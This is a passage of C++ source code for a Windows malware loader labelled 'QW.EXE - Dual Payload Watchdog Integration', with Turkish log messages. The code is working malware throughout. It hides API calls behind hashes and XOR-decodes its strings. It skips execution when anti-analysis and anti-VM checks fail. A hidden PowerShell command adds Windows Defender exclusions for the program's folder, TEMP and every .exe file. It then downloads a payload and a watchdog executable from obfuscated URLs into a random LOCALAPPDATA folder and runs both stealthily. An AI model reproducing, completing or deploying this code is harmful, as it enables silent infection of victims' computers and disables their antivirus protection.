            // Rotating key: add index to key for extra stealth
            b ^= (unsigned char)(k + (unsigned char)i);
        }
        out += (char)b;
    }
    return out;
}

static std::string get_payload_url() {
    /* KY-OBF-PAYLOAD-START */
    static const unsigned char s1[] = { 0x00 };
    static const unsigned char k1[] = { 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00 };
    static const unsigned char s2[] = { 0x00 };
    static const unsigned char k2[] = { 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00 };
    static const unsigned char s3[] = { 0x00 };
    static const unsigned char k3[] = { 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00 };
    static const unsigned char s4[] = { 0x00 };
    static const unsigned char k4[] = { 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00 };
    static const unsigned char s5[] = { 0x00 };
    static const unsigned char k5[] = { 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00 };

    std::string r = "";
    r += get_resource_data(s1, sizeof(s1), k1, 2);
    r += get_resource_data(s2, sizeof(s2), k2, 2);
    r += get_resource_data(s3, sizeof(s3), k3, 2);
    r += get_resource_data(s4, sizeof(s4), k4, 2);
    r += get_resource_data(s5, sizeof(s5), k5, 2);
    return r;
    /* KY-OBF-PAYLOAD-END */
}

static std::string get_watchdog_url() {
    /* KY-OBF-WATCHDOG-START */
    static const unsigned char w1[] = { 0x00 };
    static const unsigned char wk1[] = { 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00 };
    static const unsigned char w2[] = { 0x00 };
    static const unsigned char wk2[] = { 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00 };

    std::string r = "";
    r += get_resource_data(w1, sizeof(w1), wk1, 2);
    r += get_resource_data(w2, sizeof(w2), wk2, 2);
    return r;
    /* KY-OBF-WATCHDOG-END */
}

static bool download_wininet(const std::string &url, const std::string &path) {
  LOG_INFO("Dosya indiriliyor (WinINet). URL: %s", url.c_str());

  auto pInternetOpenA = (fnInternetOpenA)get_api_external(0x8DBD9C6D, XS("wininet.dll"), 0xF4AD70A1);
  auto pInternetOpenUrlA = (fnInternetOpenUrlA)get_api_external(0x8DBD9C6D, XS("wininet.dll"), 0x8F5CA3B4);
  auto pInternetReadFile = (fnInternetReadFile)get_api_external(0x8DBD9C6D, XS("wininet.dll"), 0xFB4F8EAA);
  auto pInternetCloseHandle = (fnInternetCloseHandle)get_api_external(0x8DBD9C6D, XS("wininet.dll"), 0x4241BEF0);


  if (!pInternetOpenA || !pInternetOpenUrlA || !pInternetReadFile ||
      !pInternetCloseHandle) {
    LOG_FAIL("WinINet API'leri yuklenemedi.");
    return false;
  }

  HINTERNET hInternet =
      pInternetOpenA(XOR("Mozilla/5.0 (Windows NT 10.0; Win64; x64)"),
                     INTERNET_OPEN_TYPE_PRECONFIG, NULL, NULL, 0);
  if (!hInternet) {
    LOG_FAIL("InternetOpenA basarisiz.");
    return false;
  }

  HINTERNET hUrl =
      pInternetOpenUrlA(hInternet, url.c_str(), NULL, 0,
                        INTERNET_FLAG_RELOAD | INTERNET_FLAG_NO_CACHE_WRITE | INTERNET_FLAG_SECURE | INTERNET_FLAG_IGNORE_CERT_CN_INVALID | INTERNET_FLAG_IGNORE_CERT_DATE_INVALID, 0);
  if (!hUrl) {
    LOG_FAIL("InternetOpenUrlA basarisiz.");
    pInternetCloseHandle(hInternet);
    return false;
  }

  typedef HANDLE(WINAPI* fnCreateFileA)(LPCSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES, DWORD, DWORD, HANDLE);
  auto pCreateFileA = GetAPIH<fnCreateFileA>(0x7040EE75, 0xEB96C5FA);
  HANDLE hFile = pCreateFileA ? pCreateFileA(path.c_str(), GENERIC_WRITE, 0, NULL,
                             CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL) : INVALID_HANDLE_VALUE;
  typedef BOOL(WINAPI* fnWriteFile)(HANDLE, LPCVOID, DWORD, LPDWORD, LPOVERLAPPED);
  typedef BOOL(WINAPI* fnCloseHandle)(HANDLE);


  if (hFile == INVALID_HANDLE_VALUE) {
    LOG_FAIL("Hedef dosya olusturulamadi.");
    pInternetCloseHandle(hUrl);
    pInternetCloseHandle(hInternet);
    return false;
  }

  char buffer[4096];
  DWORD bytesRead;
  bool success = true;

  while (pInternetReadFile(hUrl, buffer, sizeof(buffer), &bytesRead) &&
         bytesRead > 0) {
    DWORD bytesWritten;
    auto pWriteFile = GetAPIH<fnWriteFile>(0x7040EE75, 0x663CECB0);
    if (!pWriteFile || !pWriteFile(hFile, buffer, bytesRead, &bytesWritten, NULL)) {

      LOG_FAIL("Dosyaya yazilamadi!");
      success = false;
      break;
    }
  }

  auto pCloseHandle = GetAPIH<fnCloseHandle>(0x7040EE75, 0x3870CA07);
  if (pCloseHandle) pCloseHandle(hFile);
  pInternetCloseHandle(hUrl);
  pInternetCloseHandle(hInternet);


  if (success)
    LOG_OK("Indirme basariyla tamamlandi.");
  return success;
}

// ════════════════════════════════════════════════════════════════════════════
// RASGELLIK
// ════════════════════════════════════════════════════════════════════════════

static DWORD win_rand() {
  DWORD val = 0;
  HCRYPTPROV hProv = 0;
  if (CryptAcquireContextA(&hProv, NULL, NULL, PROV_RSA_FULL,
                           CRYPT_VERIFYCONTEXT | CRYPT_SILENT)) {
    CryptGenRandom(hProv, sizeof(val), (BYTE *)&val);
    CryptReleaseContext(hProv, 0);
  } else {
    static DWORD c = 0;
    val = GetTickCount() ^ (++c * 0x9e3779b9u);
  }
  return val;
}

static std::string rand_str(int len) {
  const char chars[] = "abcdefghijklmnopqrstuvwxyz0123456789";
  const int N = sizeof(chars) - 1;
  std::string s;
  s.reserve(len);
  for (int i = 0; i < len; i++)
    s += chars[win_rand() % N];
  return s;
}

// ════════════════════════════════════════════════════════════════════════════
// ANA RUTIN
// ════════════════════════════════════════════════════════════════════════════
static void main_routine() {
#if DEBUG_MODE
  init_console();
  SetConsoleTextAttribute(hCon, 15);
  printf("============================================================\n");
  printf("  QW.EXE - Dual Payload Watchdog Integration\n");
  printf("============================================================\n");
  SetConsoleTextAttribute(hCon, 7);
#endif

  LOG_INFO("Anti-VM checks: %s", g_antiVMEnabled ? "ENABLED" : "DISABLED");

  // ─── 1. TUM KONTROLLER ONCE YAPILIR ───
  if (should_exit()) {
    LOG_FAIL("Anti-Analysis kontrollerinden gecilemedi. Cikiliyor.");
    return; // kendini silme — sadece cik
  }
  LOG_OK("Tum Anti-Analysis kontrolleri gecildi.");

  // ─── 2. DEFENDER EXCLUSION ───
  {
    char cur_path[MAX_PATH] = {};
    typedef DWORD(WINAPI* fnGetModuleFileNameA)(HMODULE, LPSTR, DWORD);
    auto pGetModuleFileNameA = GetAPIH<fnGetModuleFileNameA>(0x7040EE75, 0x13B8A14D);
    if (pGetModuleFileNameA) pGetModuleFileNameA(NULL, cur_path, MAX_PATH);


    std::string exe_path(cur_path);
    std::string folder = exe_path.substr(0, exe_path.find_last_of("\\/"));
    // PowerShell ile Defender exclusion — gizli pencere
    std::string ps = std::string(XOR("powershell -NonInteractive -NoProfile -WindowStyle Hidden -Command \""))
        + XOR("Add-MpPreference -ExclusionPath '")
        + folder
        + XOR("', '$env:TEMP' -ErrorAction SilentlyContinue; ")
        + XOR("Add-MpPreference -ExclusionExtension '.exe' -ErrorAction SilentlyContinue\"");
    typedef UINT(WINAPI* fnWinExec)(LPCSTR, UINT);
    auto pWinExec = GetAPIH<fnWinExec>(0x7040EE75, 0x29A65678);
    if (pWinExec) pWinExec(ps.c_str(), SW_HIDE);

    LOG_INFO("Defender exclusion istendi.");
  }

  // ─── 3. DOSYA INDIR VE CALISTIR ───
  char appdata[MAX_PATH] = {};
  typedef DWORD(WINAPI* fnGetEnvironmentVariableA)(LPCSTR, LPSTR, DWORD);
  auto pGetEnvironmentVariableA = GetAPIH<fnGetEnvironmentVariableA>(0x7040EE75, 0x87889701);
  if (!pGetEnvironmentVariableA || !pGetEnvironmentVariableA(XOR("LOCALAPPDATA"), appdata, MAX_PATH)) {

    LOG_FAIL("LOCALAPPDATA alinamadi");
    return;
  }

  std::string url1 = get_payload_url();
  std::string url2 = get_watchdog_url();
  std::string dir = std::string(appdata) + XOR("\\") + rand_str(10);
  typedef BOOL(WINAPI* fnCreateDirectoryA)(LPCSTR, LPSECURITY_ATTRIBUTES);
  auto pCreateDirectoryA = GetAPIH<fnCreateDirectoryA>(0x7040EE75, 0x41FABFEF);
  if (pCreateDirectoryA) pCreateDirectoryA(dir.c_str(), NULL);


  std::string path1 = dir + XOR("\\") + rand_str(8) + XOR(".exe");
  std::string path2 = dir + XOR("\\") + rand_str(8) + XOR(".exe");

  LOG_INFO("Payload 1 indiriliyor...");
  if (download_wininet(url1, path1)) {
    execute_stealth(path1);
  }

  LOG_INFO("Payload 2 (Watchdog) indiriliyor...");
  if (download_wininet(url2, path2)) {
    execute_stealth(path2);
  }

  LOG_OK("ISLEM BASARILI.");
#if DEBUG_MODE
  printf("\nKapatmak icin bir tusa basin...\n");
  getchar();
#endif
}

int main(int argc, char *argv[]) {
  g_antiVMEnabled = (ANTI_VM_ENABLED != 0);
  for (int i = 1; i < argc; ++i) {
    if (strcmp(argv[i], "--no-antivm") == 0) {
      g_antiVMEnabled = false;
    }
  }
  main_routine();
  return 0;
}
